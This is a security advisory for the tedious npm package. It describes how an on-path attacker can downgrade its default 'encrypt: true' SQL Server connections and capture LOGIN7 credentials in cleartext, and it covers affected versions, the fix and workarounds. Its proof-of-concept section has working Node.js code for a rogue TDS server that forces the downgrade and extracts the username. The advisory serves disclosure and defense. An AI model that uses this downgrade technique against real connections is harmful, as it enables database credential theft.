---
title: 'Default encrypt: true sends LOGIN7 credentials in cleartext when the server declines encryption in PRELOGIN'
summary: 'Someone in the middle can flip one byte before TLS starts and tedious carries on unencrypted, sending the SQL username and password in the clear despite encrypt: true.'
ghsa: GHSA-wj7m-ffj3-574h
repo: tediousjs/tedious
severity: high
cvss: CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N
score: 7.4
cwes: [CWE-319, CWE-757]
ecosystem: npm
packages:
  - { name: tedious, affected: '< 20.3.7', patched: 20.3.7 }
fixes:
  - https://github.com/tediousjs/tedious/commit/94d9df424b8027d589c7cb849d5cf418d7fb53fd
  - https://github.com/tediousjs/tedious/pull/1821
credits:
  - { login: NotAFlightRisk, role: finder }
  - { login: cheenamalhotra, role: reporter }
  - { login: tsiakoulias, role: finder }
  - { login: arthurschreiber, role: remediation_developer }
timeline:
  - { date: 2026-09-28, event: reported }
  - { date: 2026-10-11, event: patched }
  - { date: 2026-10-11, event: released, note: 20.3.7 }
  - { date: 2026-10-11, event: published }
links:
  - { label: 20.3.7 release notes, url: 'https://github.com/tediousjs/tedious/releases/tag/v20.3.7' }
  - { label: 'MS-TDS 2.2.6.5, PRELOGIN', url: 'https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-tds/60f56408-0188-4cd5-8b90-25c6f2423868' }
---

## Summary

tedious connects with `encrypt: true` by default, but in that mode it only starts the TLS handshake when the server's PRELOGIN response advertises encryption as `ON` or `REQ`. If the PRELOGIN response advertises `NOT_SUP` (0x02) or `OFF` (0x00), the client proceeds without TLS and sends the LOGIN7 packet, which carries the username and password, in cleartext. The PRELOGIN exchange happens before any TLS, so an on-path attacker can flip that one byte and downgrade a connection the caller asked to be encrypted. No error or warning is raised. This also sidesteps `trustServerCertificate: false`, because no certificate is ever validated when no handshake occurs.

## Proof of concept

A plain-TCP server answers the client's PRELOGIN with `ENCRYPTION = NOT_SUP`, then inspects the next packet the client sends. Run against a default `npm i tedious@20.0.0`:

```js
const net = require('net');
const { Connection } = require('tedious');

// PRELOGIN response: one ENCRYPTION option (=0x02 NOT_SUP) + terminator.
const prelogin = Buffer.from([0x01, 0x00, 0x06, 0x00, 0x01, 0xFF, 0x02]);
const packet = (type, body) => Buffer.concat([Buffer.from([type, 0x01, 0x00, 8 + body.length, 0, 0, 0, 0]), body]);

const server = net.createServer((socket) => {
  let seenPrelogin = false;
  socket.on('data', (data) => {
    if (!seenPrelogin) { seenPrelogin = true; return socket.write(packet(0x04, prelogin)); }
    console.log('client next packet, TDS type 0x' + data[0].toString(16));
    const p = data.subarray(8);
    const u = p.subarray(p.readUInt16LE(40), p.readUInt16LE(40) + p.readUInt16LE(42) * 2).toString('ucs2');
    console.log('cleartext userName on the wire:', JSON.stringify(u));
    process.exit(0);
  });
});
server.listen(0, '127.0.0.1', () => {
  const c = new Connection({ server: '127.0.0.1', options: { port: server.address().port },
    authentication: { type: 'default', options: { userName: 'sa', password: 'S3cr3t!' } } });
  c.on('connect', () => {});
  c.connect();
});
```

The server receives TDS type `0x10` (LOGIN7) in cleartext and prints `userName: "sa"`; the password sits beside it (the TDS obfuscation is a reversible nibble-swap and XOR). If the server instead answers `ENCRYPTION = ON`, the client begins the TLS handshake, so the single server-controlled byte decides whether the credentials are protected.

## Impact

An active on-path attacker between a tedious client and its SQL Server can strip encryption from any default-configuration connection by rewriting the cleartext PRELOGIN encryption byte. The credential-bearing LOGIN7 packet then goes out in the clear and the rest of the session is unprotected, while the application believes the connection is encrypted. This includes servers that mandate encryption, such as Azure SQL, which negotiates `REQ`. MS-TDS says a client that sent `ENCRYPT_ON` and receives `NOT_SUP` should not continue; tedious continues in cleartext instead.

The `encrypt: 'strict'` mode (TDS 8.0), which wraps the socket in TLS before PRELOGIN, is not affected. This is specific to the default boolean `encrypt` negotiation.

## Affected versions

All versions before `20.3.7`. The fail-open negotiation has been present since TLS support was introduced in `0.0.7`.

The issue is fixed in `20.3.7`.

## Remediation

Upgrade to `20.3.7` or later. The fix rejects the connection with an `EENCRYPT` error before sending `LOGIN7` whenever `encrypt: true` is set and the server does not respond with `ON` or `REQ`.

Note that after upgrading, connections with `encrypt: true` to servers that do not support encryption will fail. If unencrypted connections are actually intended, set `encrypt: false` explicitly.

## Workarounds

- Use `encrypt: 'strict'` with servers that support TDS 8.0 (SQL Server 2022 and later, Azure SQL).
- Otherwise, ensure the network path between client and server is protected by other means (e.g. a VPN or other authenticated, encrypted tunnel).
